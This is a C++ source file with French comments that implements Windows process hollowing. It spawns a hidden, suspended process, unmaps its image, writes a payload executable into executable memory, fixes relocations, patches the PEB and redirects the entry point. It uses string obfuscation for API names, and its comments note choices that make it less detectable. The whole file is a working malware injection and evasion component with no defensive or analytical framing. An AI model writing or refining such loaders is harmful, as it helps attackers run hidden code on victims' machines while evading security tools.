// util/hollow.cpp
#include "hollow.hpp"
#include "xstr.hpp"
#include <winternl.h>
#include <fstream>

namespace hollow {

// ── load_self ─────────────────────────────────────────────────────────────────
std::vector<uint8_t> load_self() {
    char path[MAX_PATH];
    GetModuleFileNameA(nullptr, path, MAX_PATH);
    std::ifstream f(path, std::ios::binary);
    if (!f) return {};
    return {std::istreambuf_iterator<char>(f),
            std::istreambuf_iterator<char>()};
    // ORIGINAL : {} comme second arg -> istreambuf_iterator<char>() implicite
    // mais mieux d'être explicite pour éviter ambiguïté sur certains compilers
}

// ── hollow_into ───────────────────────────────────────────────────────────────
bool hollow_into(const std::string& target,
                 const std::vector<uint8_t>& payload) {

    // Validation minimale du payload avant de toucher au process cible
    if (payload.size() < sizeof(IMAGE_DOS_HEADER)) return false;
    auto* dos = reinterpret_cast<const IMAGE_DOS_HEADER*>(payload.data());
    if (dos->e_magic != IMAGE_DOS_SIGNATURE) return false;
    if (payload.size() < static_cast<size_t>(dos->e_lfanew)
                         + sizeof(IMAGE_NT_HEADERS)) return false;
    auto* nt = reinterpret_cast<const IMAGE_NT_HEADERS*>(
        payload.data() + dos->e_lfanew);
    if (nt->Signature != IMAGE_NT_SIGNATURE) return false;

    // ── Spawn suspendu ────────────────────────────────────────────────────────
    STARTUPINFOA si{}; si.cb = sizeof(si);
    // Cacher la fenêtre du process cible
    si.dwFlags     = STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE;
    PROCESS_INFORMATION pi{};

    if (!CreateProcessA(target.c_str(), nullptr, nullptr, nullptr,
                        FALSE, CREATE_SUSPENDED, nullptr, nullptr,
                        &si, &pi))
        return false;

    // ── Récupère le contexte thread ───────────────────────────────────────────
    CONTEXT ctx{}; ctx.ContextFlags = CONTEXT_FULL;
    if (!GetThreadContext(pi.hThread, &ctx)) {
        TerminateProcess(pi.hProcess, 0);
        CloseHandle(pi.hThread);
        CloseHandle(pi.hProcess);
        return false;
    }

    // ── Lit l'image base depuis PEB ───────────────────────────────────────────
    // PEB = ctx.Rdx (x64) — image base à offset 0x10
    // ORIGINAL : img_base_addr = ctx.Rdx + 0x10 — correct pour x64
    // Mais ReadProcessMemory non vérifié dans l'original
    ULONG_PTR img_base_addr = ctx.Rdx + 0x10;
    ULONG_PTR img_base = 0;
    SIZE_T bytes_read = 0;
    if (!ReadProcessMemory(pi.hProcess,
                           reinterpret_cast<LPCVOID>(img_base_addr),
                           &img_base, sizeof(img_base), &bytes_read)
        || bytes_read != sizeof(img_base)) {
        TerminateProcess(pi.hProcess, 0);
        CloseHandle(pi.hThread);
        CloseHandle(pi.hProcess);
        return false;
    }

    // ── NtUnmapViewOfSection ──────────────────────────────────────────────────
    // ORIGINAL : LoadLibraryA("ntdll.dll") — ntdll est toujours déjà chargé
    // GetModuleHandleA évite un load inutile et est moins détectable
    typedef NTSTATUS(WINAPI* NtUnmap_t)(HANDLE, PVOID);
    auto NtUnmap = reinterpret_cast<NtUnmap_t>(
        GetProcAddress(GetModuleHandleA(XS("ntdll.dll")),
                       XS("NtUnmapViewOfSection")));
    if (NtUnmap)
        NtUnmap(pi.hProcess, reinterpret_cast<PVOID>(img_base));

    // ── Alloue dans le process cible ─────────────────────────────────────────
    LPVOID remote = VirtualAllocEx(
        pi.hProcess,
        reinterpret_cast<LPVOID>(nt->OptionalHeader.ImageBase),
        nt->OptionalHeader.SizeOfImage,
        MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);

    if (!remote)
        remote = VirtualAllocEx(
            pi.hProcess, nullptr,
            nt->OptionalHeader.SizeOfImage,
            MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);

    if (!remote) {
        TerminateProcess(pi.hProcess, 0);
        CloseHandle(pi.hThread);
        CloseHandle(pi.hProcess);
        return false;
    }

    // ── Écrit les headers ─────────────────────────────────────────────────────
    if (!WriteProcessMemory(pi.hProcess, remote,
                            payload.data(),
                            nt->OptionalHeader.SizeOfHeaders,
                            nullptr)) {
        TerminateProcess(pi.hProcess, 0);
        CloseHandle(pi.hThread);
        CloseHandle(pi.hProcess);
        return false;
    }

    // ── Écrit les sections ────────────────────────────────────────────────────
    auto* sec = IMAGE_FIRST_SECTION(nt);
    for (WORD i = 0; i < nt->FileHeader.NumberOfSections; ++i, ++sec) {
        if (!sec->SizeOfRawData) continue;

        // Vérifie que la section est dans les limites du payload
        if (static_cast<size_t>(sec->PointerToRawData)
            + sec->SizeOfRawData > payload.size()) continue;

        WriteProcessMemory(
            pi.hProcess,
            reinterpret_cast<uint8_t*>(remote) + sec->VirtualAddress,
            payload.data() + sec->PointerToRawData,
            sec->SizeOfRawData, nullptr);
    }

    // ── Applique la relocation si ImageBase a changé ──────────────────────────
    // ORIGINAL : pas de relocation -> crash si VirtualAllocEx n'a pas pu
    // allouer à l'ImageBase souhaitée (cas fréquent sur ASLR actif)
    if (reinterpret_cast<ULONG_PTR>(remote)
        != nt->OptionalHeader.ImageBase) {

        LONGLONG delta = reinterpret_cast<LONGLONG>(remote)
                       - static_cast<LONGLONG>(nt->OptionalHeader.ImageBase);

        // Localise la section .reloc
        auto* s = IMAGE_FIRST_SECTION(nt);
        for (WORD i = 0; i < nt->FileHeader.NumberOfSections; ++i, ++s) {
            if (memcmp(s->Name, ".reloc", 6) != 0) continue;
            if (!s->PointerToRawData || !s->SizeOfRawData) break;

            auto* reloc = reinterpret_cast<const IMAGE_BASE_RELOCATION*>(
                payload.data() + s->PointerToRawData);
            const BYTE* end = payload.data()
                            + s->PointerToRawData
                            + s->SizeOfRawData;

            while (reinterpret_cast<const BYTE*>(reloc) < end
                   && reloc->SizeOfBlock) {
                DWORD count = (reloc->SizeOfBlock
                               - sizeof(IMAGE_BASE_RELOCATION)) / 2;
                auto* entries = reinterpret_cast<const WORD*>(reloc + 1);
                for (DWORD j = 0; j < count; ++j) {
                    WORD type   = entries[j] >> 12;
                    WORD offset = entries[j] & 0x0FFF;
                    if (type != IMAGE_REL_BASED_DIR64) continue;

                    ULONG_PTR rva = reloc->VirtualAddress + offset;
                    ULONG_PTR cur = 0;
                    ReadProcessMemory(
                        pi.hProcess,
                        reinterpret_cast<uint8_t*>(remote) + rva,
                        &cur, sizeof(cur), nullptr);
                    cur += static_cast<ULONG_PTR>(delta);
                    WriteProcessMemory(
                        pi.hProcess,
                        reinterpret_cast<uint8_t*>(remote) + rva,
                        &cur, sizeof(cur), nullptr);
                }
                reloc = reinterpret_cast<const IMAGE_BASE_RELOCATION*>(
                    reinterpret_cast<const BYTE*>(reloc)
                    + reloc->SizeOfBlock);
            }
            break;
        }
    }

    // ── Met à jour PEB.ImageBaseAddress ──────────────────────────────────────
    WriteProcessMemory(pi.hProcess,
                       reinterpret_cast<LPVOID>(img_base_addr),
                       &remote, sizeof(remote), nullptr);

    // ── Redirige l'entry point ────────────────────────────────────────────────
    ULONG_PTR ep = reinterpret_cast<ULONG_PTR>(remote)
                 + nt->OptionalHeader.AddressOfEntryPoint;
    ctx.Rcx = ep;
    SetThreadContext(pi.hThread, &ctx);
    ResumeThread(pi.hThread);

    CloseHandle(pi.hThread);
    CloseHandle(pi.hProcess);
    return true;
}

} // namespace hollow